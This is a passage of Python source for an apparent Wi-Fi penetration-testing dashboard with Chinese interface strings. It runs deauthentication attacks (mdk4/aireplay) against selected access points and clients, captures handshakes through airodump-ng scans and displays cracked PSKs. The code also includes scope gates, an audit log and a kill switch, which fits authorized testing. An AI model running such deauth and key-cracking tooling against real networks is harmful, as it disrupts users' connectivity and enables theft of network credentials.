                self._alert("越界拒绝", reason)
                return
        if self.demo:
            self.log("演示：deauth 样例，未执行。")
            return
        if ap is None:
            self._alert("deauth 被拒", "需要目标信道：先点选目标 AP。")
            return
        try:
            backend, note = resolve_deauth_backend(
                self._deauth_backend_var.get())
        except ValueError as exc:
            self._alert("deauth 被拒", str(exc))
            return
        self.log(f"deauth 后端：{backend}（{note}）")
        macs = [st["mac"] for st in (stations or [])]
        cancel = threading.Event()
        q = self._ui_queue
        runner = ChainRunner(
            log_cb=lambda line: _put_log_bounded(q, line),
            cancel=cancel)
        pseudo = -1
        if not self.parallel.register(pseudo, runner, cancel=cancel):
            self._alert("射频占用", "已有射频任务在运行。")
            return

        def _work():
            try:
                ch = int(ap["channel"])
                ok, why = nic.switch_channel(
                    ch, self._monitor_iface, self._attack_iface)
                q.put(("log", f"手动 deauth 换信道 {ch}："
                              f"{'PASS' if ok else 'FAIL'}（{why}）"))
                if not ok or cancel.is_set():
                    return
                clients_file = None
                if backend == "mdk4" and len(macs) > 1:
                    fd, clients_file = tempfile.mkstemp(
                        prefix="vizcrack-deauth-", suffix=".txt")
                    os.close(fd)
                    write_deauth_clients_file(macs, clients_file)
                cmds = deauth_commands(
                    backend, bssid, str(ch), stations=macs or None,
                    clients_file=clients_file,
                    iface=self._monitor_iface)
                for cmd in cmds:
                    if cancel.is_set():
                        break
                    q.put(("log", f"deauth：{' '.join(cmd)}"))
                    res = runner.run(cmd, timeout_s=30)
                    q.put(("log", f"deauth 结果 rc={res.get('rc')} "
                                  f"stopped={res.get('stopped')}"))
            except Exception as exc:
                q.put(("log", f"手动 deauth 异常：{exc!r}"))
            finally:
                self.parallel.unregister(pseudo)
                self.restore_card(reason="手动 deauth 结束")

        threading.Thread(target=_work, daemon=True,
                         name="manual-deauth").start()

    def _deauth_selected_station(self) -> None:
        # 设备树多选：选中的设备都打；没选就提示（广播另有按钮）。
        stations = self._selected_stations()
        if not stations:
            self._alert("未选设备", "请先在连接设备列表里点选设备，"
                        "或用「全部设备 deauth（广播）」。")
            return
        self._deauth_targets(stations)

    def _deauth_broadcast(self) -> None:
        self._deauth_targets(None)

    # -- live scan (P0) ---------------------------------------------------------
    def _rebuild_monitor(self) -> bool:
        """Rebuild the monitor interface in-platform (v0.4.14, merged into v0.4.16).

        Done inside the platform with `iw dev <parent> interface
        add <mon> type monitor` + up — no external script and no
        saved-network connection (nic-no-saved-net-v1). The
        rebuild channel comes from the selected target, else the
        monitor interface's current channel, else default 6.

        Safety: refuse while a live scan is running — rebuilding
        deletes wlan1mon under a running airodump and orphans it
        (same rule as the script: stop the scan first, rebuild,
        then start a fresh scan).
        """
        if self.demo:
            self.log("演示模式：重建监听口未执行（样例）。")
            return False
        if self.parallel.active_count() > 0:
            self.log("重建监听口被拒：射频任务正在运行。")
            self._alert("射频占用", "已有射频任务在运行，先一键停止。")
            return False
        if self._scan_proc is not None:
            self.log("重建监听口被拒：实时扫描正在运行，先点「停止实时扫描」，再重建。")
            self._alert("扫描正在运行",
                        "先点「停止实时扫描」，再重建监听口（重建会删掉正在被扫描用的监听口）。")
            return False
        # nic-no-saved-net-v1: 信道由选中目标决定，其次监听口
        # 当前信道，最后默认 6；不再用攻击卡关联的保存网络信道。
        sel = self._selected_ap() or {}
        sel_ch = str(sel.get("channel") or "")
        if sel_ch.isdigit() and 1 <= int(sel_ch) <= 200:
            ch, ch_reason = int(sel_ch), f"选中目标 {sel.get('ssid','')} 信道 {sel_ch}"
        else:
            ch, ch_reason = nic.current_scan_channel(
                self._monitor_iface, self._attack_iface)
        cmds = nic.start_interface_commands(
            self._monitor_iface, parent=self._attack_iface, channel=ch)
        for res in nic.run_commands(cmds):
            self.log(f"重建监听口：{' '.join(res['cmd'])} → rc={res['rc']} {res['out'][:120]}")
        ready, reason = nic.wlan1mon_ready(self._monitor_iface)
        if ready:
            # nic-fresh-monitor-v1: no channel bounce. The old
            # ch→1→ch bounce relied on switch_channel, whose
            # unassociated+rc=0 check is a false success on this
            # driver (radio stayed on CH1, Kali 2026-12-19).
            # A fresh interface plus one direct set-channel is
            # the verified sequence (manual del+add+set 11
            # restored hopping, Kali 2026-12-19); recreate
            # alone with no set left the radio stuck on CH1
            # under the hopping scan, reproduced in-platform.
            # Always set once: selected target channel, else
            # current/default channel.
            ok, why = nic.switch_channel(
                ch, self._monitor_iface, self._attack_iface)
            self.log(f"监听口信道设为 {ch}："
                     f"{'成功' if ok else '失败'}（{why}）")
            ready, reason = nic.wlan1mon_ready(self._monitor_iface)
        self.log(f"重建监听口（信道 {ch}，{ch_reason}）：{'就绪' if ready else '未就绪'}（{reason}）")
        if not ready:
            self._alert(f"{self._monitor_iface} 未就绪",
                        f"重建后 {self._monitor_iface} 仍未就绪（{reason}）。"
                        "平台需以 root 运行，确认网卡在位后重点「启动」。")
        self._refresh_nic()
        self._refresh_preflight()
        return ready

    def _clear_scan_results(self) -> None:
        """scan-clear-v1: empty AP/device lists and the chart.

        Called when a new live scan actually starts, so the list
        only ever shows the current round. Selection goes with
        the rows; the scan timestamp resets so freshness checks
        cannot treat cleared data as current.
        """
        cleared = len(getattr(self, "aps", None) or [])
        self.aps, self.stations = [], []
        self._ap_display_order = []
        self._aps_updated_at = None
        self._refresh_ap_list()
        self._show_devices("")
        self._draw_charts()
        if cleared:
            self.log(f"重新扫描：已清理上一轮 AP 列表（{cleared} 个）。")

    def _start_live_scan(self) -> None:
        if self._radio_busy_refuse("实时扫描"):
            return
        allowed, gate_reason = self._gate_active_action("live scan")
        if not allowed:
            self.log(f"主动动作被拒：{gate_reason}")
            self._alert("主动动作被拒", gate_reason)
            return
        if self.demo:
            self.log("演示模式：实时扫描用样例数据，不启动 airodump。")
            return
        if self._scan_proc is not None or self._scan_starting:
            self.log("实时扫描已在运行。")
            return
        # nic-fresh-monitor-v1: every scan round starts from a
        # freshly recreated monitor interface. A reused one can
        # report ready while the radio is stuck on CH1 and the
        # hopping scan hears nothing else (Kali 2026-12-19).
        # No confirmation prompt: rebuilding is the default,
        # the human only selects the target and approves.
        if not self._rebuild_monitor():
            self.log("实时扫描未启动：监听口重建未成功，不用旧状态盲扫。")
            return
        # scan-clear-v1: a fresh scan starts from an empty list —
        # stale APs from the previous scan (old channel/signal,
        # APs no longer present) must not mix into the new round.
        # Only here, after every gate passed and no scan is
        # running: a refused or duplicate start keeps the list.
        self._clear_scan_results()
        self._scan_starting = True
        self._scan_stop.clear()
        self._scan_generation += 1
        gen = self._scan_generation
        thread = threading.Thread(target=self._scan_thread,
                                  args=(gen,), daemon=True)
        thread.start()
        self.log(f"实时扫描已启动（airodump-ng 全信道跳频，{self._monitor_iface}）。")

    def _stop_scan_procs(self) -> bool:
        """Stop every scan airodump this Dashboard owns (v0.4.18).

        Reaps the tracked proc AND sweeps for untracked own scans
        (pre-fix double-start leftovers, spawn-window leaks) — the
        single-handle reap is what left orphans running after close
        on 2026-12-02. Anything the sweep finds beyond the tracked
        proc is logged by PID (visible, not silent); anything that
        survives SIGKILL is logged as a loud warning with the manual
        fallback, never swallowed. Returns True if any scan proc
        was found at all.
        """
        self._scan_stop.set()
        self._scan_generation += 1
        found = False
        proc = self._scan_proc
        if proc is not None:
            found = True
            _reap_scan_proc(proc)
            if self._scan_proc is proc:
                self._scan_proc = None
        reaped, survivors = _reap_own_scan_procs()
        if reaped:
            found = True
            self.log(f"另外清理了 {len(reaped)} 个未登记的扫描进程："
                     f"{', '.join(map(str, reaped))}"
                     "（双击竞态/旧版本残留，见 v0.4.18 说明）。")
        if survivors:
            found = True
            self.log(f"警告：以下扫描进程未能杀掉：{', '.join(map(str, survivors))}"
                     "，请手动执行 sudo pkill -f airodump-ng 后重开扫描。")
        self._scan_starting = False
        return found

    def _stop_live_scan(self) -> None:
        """Stop ONLY the live scan (v0.4.9).

        Promised 2026-11-24 09:07: the user asked whether the live
        scan can be stopped after a handshake starts. There was no
        scan-only control — _scan_stop was set only by _stop_all
        (one-click stop: kills attack tasks AND triggers the Kill
        Switch lock) and _on_close. This sets the scan flag and
        reaps the scan proc only: attack tasks keep running, no
        lock is set, no task is marked failed.
        """
        if not self._stop_scan_procs():
            self.log("实时扫描未在运行。")
            return
        self.log("实时扫描已停止（仅停止扫描，攻击任务不受影响，未触发 Kill Switch）。")

    def _start_scan_proc(self, cmd: list[str]) -> subprocess.Popen | None:
        """Start airodump, retrying once via pkexec if it dies at once.

        As a normal user airodump-ng exits immediately (no CAP_NET_ADMIN /
        CAP_NET_RAW) and leaves a <defunct> zombie with no CSV at all
        (Kali 2026-11-23 23:38) — the old code kept claiming the scan was
        running. Direct first (works as root, or with file capabilities
        on airodump-ng); pkexec second (graphical password prompt).
        Returns the live process, or None after logging the failure.
        """
        def _spawn(c: list[str]) -> subprocess.Popen | None:
            try:
                # v0.4.9: stdin DEVNULL, same as ChainRunner — a
                # scan/scan-retry tool must never inherit the launch
                # terminal's stdin and block on it (see chains.py).
                return subprocess.Popen(
                    c, stdin=subprocess.DEVNULL,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL, start_new_session=True)
            except OSError as exc:
                self._ui_queue.put(("log", f"实时扫描启动失败：{exc}"))
                return None

        proc = _spawn(cmd)
        if proc is None:
            return None
        # v0.4.7: register the proc with the Dashboard IMMEDIATELY,
        # before the 2 s liveness check — the old code only assigned
        # self._scan_proc after the check returned, so a close during
        # those 2 s found _scan_proc None, reaped nothing, and the
        # scan thread then stored the live proc and orphaned it (the
        # e2e SIGTERM test caught exactly this race).
        self._scan_proc = proc
        time.sleep(2)
        if proc.poll() is None:
            return proc
        rc = proc.poll()
        _reap_scan_proc(proc)
        self._scan_proc = None
        if self._scan_stop.is_set():
            # Closing while the scan was starting: never retry, the
            # user already asked to stop.
            return None
        if os.geteuid() != 0:
            pk_cmd = nic.privileged(cmd)
            if pk_cmd != cmd:
                self._ui_queue.put(
                    ("log", f"airodump 直接启动失败（rc={rc}），改用 pkexec 重试。"))
                proc2 = _spawn(pk_cmd)
                if proc2 is None:
                    return None
                self._scan_proc = proc2
                time.sleep(2)
                if proc2.poll() is None:
                    return proc2
                rc2 = proc2.poll()
                _reap_scan_proc(proc2)
                self._scan_proc = None
                self._ui_queue.put(
                    ("log", f"实时扫描启动失败：airodump 经 pkexec 也退出了（rc={rc2}）；请以 root 启动平台，或给 airodump-ng 文件权限（sudo setcap cap_net_raw,cap_net_admin+eip $(which airodump-ng)）。"))
                return None
        self._ui_queue.put(
            ("log", f"实时扫描启动失败：airodump 已退出（rc={rc}），可能缺 root 权限。"))
        return None

    def _scan_thread(self, gen: int = 0) -> None:
        # v0.4.3: airodump-ng never overwrites an existing dump file —
        # if /tmp/vizcrack-scan-01.csv already exists it silently writes
        # -02.csv instead, while this thread kept reading the stale
        # -01.csv (Kali 2026-11-21 17:25: -01.csv mtime 16:58, platform
        # airodump running since 17:20, GUI frozen on 16:58 data).
        # A per-run timestamped prefix guarantees a fresh -01.csv.
        prefix = scan_prefix()
        proc = self._start_scan_proc(
            airodump_hop_command(prefix, iface=self._monitor_iface))
        self._scan_starting = False
        if proc is None:
            self._scan_proc = None
            return
        self._scan_proc = proc
        csv_path = prefix + "-01.csv"
        warned = False
        while not self._scan_stop.is_set() and \
                gen == self._scan_generation:
            if proc.poll() is not None:
                self._ui_queue.put(
                    ("log", f"实时扫描已停止：airodump 已退出（rc={proc.poll()}）。"))
                break
            if self._scan_stop.wait(5):
                break
            try:
                with open(csv_path, encoding="utf-8",
                          errors="ignore") as fh:
                    aps, stations = parse_airodump_csv(fh.read())
                # platform-complete-v1: empty results are sent too,
                # so vanished APs disappear from the list.
                self._ui_queue.put(("scan", (gen, aps, stations)))
            except OSError as exc:
                if not warned:
                    warned = True
                    self._ui_queue.put(
                        ("log", f"扫描 CSV 读取失败：{exc}（持续重试）"))
        _reap_scan_proc(proc)
        if self._scan_proc is proc:
            self._scan_proc = None

    # -- task detail / history / report (P1) ------------------------------------
    def _on_task_double_click(self, _event=None) -> None:
        sel = self.task_tree.selection()
        if not sel:
            return
        try:
            tid = int(self.task_tree.item(sel[0], "values")[0])
        except (ValueError, IndexError):
            return
        self._show_task_detail(tid)

    def _show_task_detail(self, tid: int) -> None:
        task = self.store.get_task(tid)
        if not task:
            return
        win = tk.Toplevel(self.root)
        win.title(f"任务 #{tid} 详情")
        win.configure(bg=BG)
        text = (
            f"SSID：{task['ssid']}\nBSSID：{task['bssid']}\n信道：{task['channel']}\n"
            f"状态：{task['state']}\n方法：{task['method']}\n进度：{task.get('progress', 0)}%\n"
            f"PTES 阶段：{ptes_stage_name(task.get('ptes_stage', ''))}\n"
            f"ATT&CK：{task.get('attck', '待填')}（方法论清单未填之前不编造）\n"
            f"速度：{task.get('speed', '')}\nWPS：{task.get('wps_status', '')}\n"
            f"握手文件：{task.get('handshake_file', '')}\n结果：{task.get('result', '')}\n"
            f"失败原因：{task.get('fail_reason', '')}\n下一步：{task.get('next_step', '')}\n"
            f"用时：{_fmt_elapsed(self.store.elapsed_s(tid))}\n"
        )
        # v0.4.11: the PSK is shown ONLY here, from memory — never in
        # the log, audit, or tasks.db.
        if tid in self._cracked_psk:
            text += format_psk_detail_line(self._cracked_psk[tid]) + "\n"
        queue_items = [q for q in self.store.list_queue()
                       if q["task_id"] == tid]
        if queue_items:
            q = queue_items[0]
            text += (f"验证队列：{q['queue_no']} 状态 {q['status']} "
                     f"建议结论 {q.get('suggested_outcome', '') or '—'} "
                     f"验证人 {q.get('verifier', '') or '—'}\n")
        history = self.store.get_signal_history(tid)
        if history:
            text += "信号历史：\n" + "\n".join(f"  {h['power']} dBm" for h in history[:10]) + "\n"
        events = self.store.get_events(tid)
        if events:
            text += "时间线：\n" + "\n".join(
                f"  {e['old_state'] or ''} → {e['new_state']} {e['note']}" for e in events) + "\n"
        tk.Label(win, text=text, bg=BG, fg=FG, font=("Monospace", 10),
                 justify="left", anchor="w").pack(padx=12, pady=8, anchor="w")
        diag_lbl = tk.Label(win, text="AI 诊断：未诊断", bg=PANEL, fg=FG,
                            font=("Monospace", 10), wraplength=500, justify="left")
        diag_lbl.pack(padx=12, pady=4, anchor="w")

        def _diagnose_task():
            result = ai_bridge.diagnose_task(task, log_tail="\n".join(self._log_lines[-20:]))
            diag_lbl.config(text=f"AI 诊断（{result['via']}）：{result['diagnosis']}")
            self.log(f"任务 #{tid} AI 诊断（{result['via']}）：{result['diagnosis'][:150]}")

        tk.Button(win, text="AI 诊断此任务", bg=PANEL, fg=FG,
                  command=_diagnose_task).pack(padx=12, pady=4, anchor="w")
        tk.Button(win, text="关闭", bg=PANEL, fg=FG,
                  command=win.destroy).pack(padx=12, pady=8, anchor="w")

    def _show_history(self) -> None:
        win = tk.Toplevel(self.root)
        win.title("历史归档")
        win.configure(bg=BG)
        tk.Label(win, text="状态（留空=全部）：", bg=BG, fg=FG).pack(anchor="w", padx=8)
        state_e = tk.Entry(win, bg=PANEL, fg=FG)
        state_e.pack(fill="x", padx=8)
        tk.Label(win, text="搜索（SSID/BSSID/方法/结果）：", bg=BG, fg=FG).pack(anchor="w", padx=8)
        q_e = tk.Entry(win, bg=PANEL, fg=FG)
        q_e.pack(fill="x", padx=8)
        tree = ttk.Treeview(win, columns=TASK_COLUMNS, show="headings", height=10)
        for col in TASK_COLUMNS:
            tree.heading(col, text=col)
            tree.column(col, width=TASK_WIDTHS.get(col, 110), anchor="w")
        tree.pack(fill="both", expand=True, padx=8, pady=4)

        def _refresh():
            for row in tree.get_children():
                tree.delete(row)
            for t in self.store.filter_tasks(state=state_e.get().strip() or None,
                                             query=q_e.get().strip()):
                tree.insert("", "end", values=(
                    t["id"], t["ssid"], t["bssid"], t["channel"], t["state"],
                    t["method"], f"{t.get('progress') or 0:.0f}%",
                    _fmt_elapsed(self.store.elapsed_s(t["id"])),
                    t["next_step"] or t["result"] or ""))
        tk.Button(win, text="筛选", bg=PANEL, fg=FG, command=_refresh).pack(padx=8, anchor="w")

        def _replay():
            path = filedialog.askopenfilename(title="选择要回放的日志文件",
                                              filetypes=[("日志", "*.txt"), ("全部", "*.*")])
            if not path:
                return
            try:
                with open(path, encoding="utf-8", errors="ignore") as fh:
                    lines = [ln.rstrip("\n") for ln in fh]
            except OSError as exc:
                self._alert("回放失败", str(exc))
                return
            self.log(f"日志回放：{path}（{len(lines)} 行）")
            for i, line in enumerate(lines):
                self.root.after(i * 50, lambda l=line: self.log(f"[回放] {l}"))
        tk.Button(win, text="回放日志文件", bg=PANEL, fg=FG, command=_replay).pack(padx=8, pady=4, anchor="w")
        _refresh()

    def _export_report(self) -> None:
        """platform-complete-v1: export on a worker."""
        log_lines = list(self._log_lines)
        preflight = self._preflight_items()
        def _work():
            try:
                dest = report.export_evidence_pack(
                    self.store, self.scope, preflight, log_lines,
                    target_label="all",
                    audit_dir=os.path.join(self._base_dir, "audit"))
                self._ui_queue.put(("log", f"证据包已导出：{dest}"))
                if not self._audit_event(
                        "读取导出", action="导出报告 / 证据包",
                        detail_ref=dest, result="已导出（含审计副本）"):
                    self._ui_queue.put(("log", "导出审计写入失败。"))
            except Exception as exc:
                self._ui_queue.put(("log", f"导出失败：{exc!r}"))
        threading.Thread(target=_work, daemon=True,
                         name="export-report").start()
        self.log("证据包导出中…")

    # -- actions -------------------------------------------------------------
    def on_stop(self) -> None:
        """One-click stop (v0.4): kill subprocesses, stop scan, mark
        tasks failed — AND lock the platform (Kill Switch). No new
        attack can start until the user explicitly unlocks it."""
        self._stop_all(lock=True)

    def _stop_all(self, lock: bool) -> None:
        """platform-complete-v1: lock first, cancel everything,
        never clear the registry (workers unregister themselves),
        restore the card. task_done from dying workers is
        idempotent in the drain."""
        if lock:
            if self.killswitch.lock("一键停止（人工）"):
                self.log("Kill Switch 已触发：平台已锁定，需解除锁定才能再动手。")
            self._refresh_lock_state()
        self._scan_generation += 1
        self._stop_scan_procs()
        self.parallel.stop_all()
        for t in self.store.attacking_tasks():
            self._done_reported.add(t["id"])
            self._transition_checked(
                t["id"], "失败", note="一键停止",
                fail_reason="手动停止",
                next_step="检查日志，确认网卡已恢复")
            task = self.store.get_task(t["id"]) or t
            if not self._audit_event(
                    "执行", action=f"任务 #{t['id']} 一键停止",
                    target=f"{task.get('ssid','')} {task.get('bssid','')}",
                    result=task.get("state", "失败")):
                self.log("一键停止审计写入失败。")
            self._write_evidence_pack(task, task.get("state", "失败"),
                                      "一键停止")
        self.log("已一键停止：取消信号已发，子进程已杀，任务已标记失败。")
        self.restore_card(reason="一键停止")
        self._refresh_tasks()
        self._refresh_queue()

    def on_ai_diagnose(self) -> None:
        summary = f"AP {len(self.aps)} 个，设备 {len(self.stations)} 个，" \
                  f"任务统计 {self.store.stats()}"
        result = ai_bridge.diagnose(summary, log_tail="\n".join(self._log_lines[-20:]))
        self.ai_lbl.config(text=result["diagnosis"][:300])
        self.log(f"AI 诊断（{result['via']}）：{result['diagnosis'][:200]}")

    def _tick(self) -> None:
        """platform-complete-v1: tick always reschedules."""
        try:
            if self._close_requested.is_set():
                self._on_close()
                return
            elapsed = int(time.time() - self.start_time)
            self.elapsed_lbl.config(
                text=f"已用时 {elapsed // 60:02d}:{elapsed % 60:02d}")
            self._drain_queue()
        except Exception as exc:
            try:
                self.log(f"界面刷新异常：{exc!r}")
            except Exception:
                pass
        finally:
            if not self._close_requested.is_set():
                try:
                    self.root.after(500, self._tick)
                except tk.TclError:
                    pass

    def _on_close(self) -> None:
        """platform-complete-v1: cancel + restore before destroy."""
        self._close_requested.set()
        self._scan_stop.set()
        try:
            self._stop_all(lock=False)
        finally:
            self.restore_card(reason="关窗")
            try:
                self.root.destroy()
            except tk.TclError:
                pass


def run_gui(demo: bool = False) -> None:
    root = tk.Tk()
    scope = Scope()
    store = TaskStore()
    dash = Dashboard(root, scope, store, demo=demo)
    _install_close_handlers(dash)
    root.mainloop()
